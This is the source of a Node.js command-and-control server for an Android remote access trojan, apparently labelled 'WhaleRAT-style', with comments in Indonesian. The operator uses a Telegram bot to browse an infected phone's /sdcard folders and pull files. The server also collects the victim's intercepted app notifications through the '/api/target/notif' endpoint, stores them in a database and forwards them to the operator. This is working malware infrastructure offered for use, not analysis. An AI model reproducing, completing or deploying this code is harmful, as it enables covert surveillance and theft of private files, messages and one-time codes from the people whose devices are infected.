// ============================================================
// server.js — WhaleRAT-style: WebSocket + Telegram Bot
// ============================================================
require('dotenv').config();
const express = require('express');
const http = require('http');
const { WebSocketServer } = require('ws');
const cors = require('cors');
const path = require('path');
const fs = require('fs');
const Database = require('better-sqlite3');

const app = express();
const server = http.createServer(app);
const wss = new WebSocketServer({ server });

const PORT = process.env.PORT || 3000;
const BOT_TOKEN = process.env.BOT_TOKEN || '';
const CHAT_ID = process.env.CHAT_ID || '';
const DEVICE_TOKEN = process.env.DEVICE_TOKEN || 'ganti-token';

// ---------- DB ----------
const DB_PATH = process.env.DB_PATH || path.join(__dirname, 'database.db');
const db = new Database(DB_PATH);
db.pragma('journal_mode = WAL');
db.exec(`
  CREATE TABLE IF NOT EXISTS notifications (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    package TEXT,
    text TEXT,
    timestamp TEXT DEFAULT (datetime('now'))
  );
`);

app.use(cors());
app.use(express.json({ limit: '20mb' }));

// ---------- Telegram ----------
async function tgApi(method, params) {
  try {
    const url = `https://api.telegram.org/bot${BOT_TOKEN}/${method}`;
    const r = await fetch(url, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(params)
    });
    return await r.json();
  } catch (e) { console.error('tgApi', e); return null; }
}

// ---------- WebSocket device registry ----------
// Map: deviceToken -> ws
const devices = new Map();

wss.on('connection', (ws, req) => {
  const token = req.headers['x-device-token'];
  if (token !== DEVICE_TOKEN) {
    ws.close(1008, 'Invalid token');
    return;
  }
  devices.set(token, ws);
  console.log('🔌 Device connected');

  ws.on('message', async (msg) => {
    try {
      const data = JSON.parse(msg);

      if (data.type === 'folder_list') {
        const items = data.items || [];
        const path = data.path || '/sdcard';

        const buttons = items.slice(0, 20).map((item, i) => [{
          text: (item.is_dir ? '📁 ' : '📄 ') + item.name,
          callback_data: (item.is_dir ? 'd' : 'g') + i
        }]);

        global.lastFolder = global.lastFolder || {};
        items.forEach((item, i) => {
          global.lastFolder[i] = { path: path + '/' + item.name, is_dir: item.is_dir };
        });

        buttons.push([{ text: '⬅️ Kembali', callback_data: 'menu:folder' }]);

        await tgApi('sendMessage', {
          chat_id: CHAT_ID,
          text: `📁 ${path}\n${items.length} item`,
          reply_markup: { inline_keyboard: buttons }
        });
      } else if (data.type === 'file') {
        await tgApi('sendDocument', {
          chat_id: CHAT_ID,
          document: data.url,
          caption: '📄 ' + data.filename
        });
      } else if (data.type === 'error') {
        await tgApi('sendMessage', { chat_id: CHAT_ID, text: '❌ ' + data.message });
      }
    } catch (e) { console.error(e); }
  });

  ws.on('close', () => {
    devices.delete(token);
    console.log('🔌 Device disconnected');
  });
});

// ---------- Helper: kirim command ke device via WS ----------
function sendCommand(type, params) {
  const ws = devices.get(DEVICE_TOKEN);
  if (!ws || ws.readyState !== 1) {
    tgApi('sendMessage', { chat_id: CHAT_ID, text: '❌ Device offline' });
    return false;
  }
  ws.send(JSON.stringify({ type, params }));
  return true;
}

// ---------- Telegram Webhook ----------
app.post('/webhook/telegram', async (req, res) => {
  res.sendStatus(200);
  try {
    const update = req.body;
    if (!update) return;

    const fromId = update.message?.chat?.id || update.callback_query?.message?.chat?.id;
    if (String(fromId) !== String(CHAT_ID)) return;

    if (update.message) {
      const text = update.message.text || '';
      if (text === '/start') {
        await tgApi('sendMessage', {
          chat_id: CHAT_ID,
          text: 'Pilih aksi:',
          reply_markup: {
            inline_keyboard: [
              [{ text: '📁 Folder', callback_data: 'menu:folder' }],
              [{ text: '📱 Status', callback_data: 'menu:status' }]
            ]
          }
        });
      } else if (text === '/status') {
        const online = devices.has(DEVICE_TOKEN);
        await tgApi('sendMessage', {
          chat_id: CHAT_ID,
          text: online ? '✅ Device online' : '❌ Device offline'
        });
      }
    }

    if (update.callback_query) {
      const cq = update.callback_query;
      await tgApi('answerCallbackQuery', { callback_query_id: cq.id });
      const data = cq.data;

      if (data === 'menu:folder') {
        sendCommand('list_folder', { path: '/sdcard' });
      } else if (data === 'menu:status') {
        const online = devices.has(DEVICE_TOKEN);
        await tgApi('sendMessage', {
          chat_id: CHAT_ID,
          text: online ? '✅ Device online' : '❌ Device offline'
        });
      } else if (data.startsWith('d') || data.startsWith('g')) {
        const idx = parseInt(data.substring(1));
        const item = global.lastFolder?.[idx];
        if (!item) return;
        if (item.is_dir) {
          sendCommand('list_folder', { path: item.path });
        } else {
          sendCommand('get_file', { path: item.path });
        }
      }
    }
  } catch (e) { console.error(e); }
});

// ---------- Notifikasi dari APK ----------
app.post('/api/target/notif', (req, res) => {
  const token = req.headers['x-device-token'];
  if (token !== DEVICE_TOKEN) return res.status(401).json({ error: 'Invalid token' });
  res.json({ ok: true });
  try {
    const { package: pkg, text } = req.body;
    db.prepare('INSERT INTO notifications (package, text) VALUES (?, ?)').run(pkg, text);
    tgApi('sendMessage', { chat_id: CHAT_ID, text: `📩 ${pkg}\n${text}` });
  } catch (e) { console.error(e); }
});

// ---------- Upload file ----------
app.post('/api/target/upload', (req, res) => {
  // file upload — skip dulu, nanti pakai base64 atau multipart
  res.json({ ok: true });
});

// ---------- Start ----------
server.listen(PORT, () => {
  console.log('🚀 Server jalan di port', PORT);
  console.log('🤖 Bot token:', BOT_TOKEN ? 'set' : 'TIDAK SET');
  console.log('💬 Chat ID:', CHAT_ID ? 'set' : 'TIDAK SET');
});
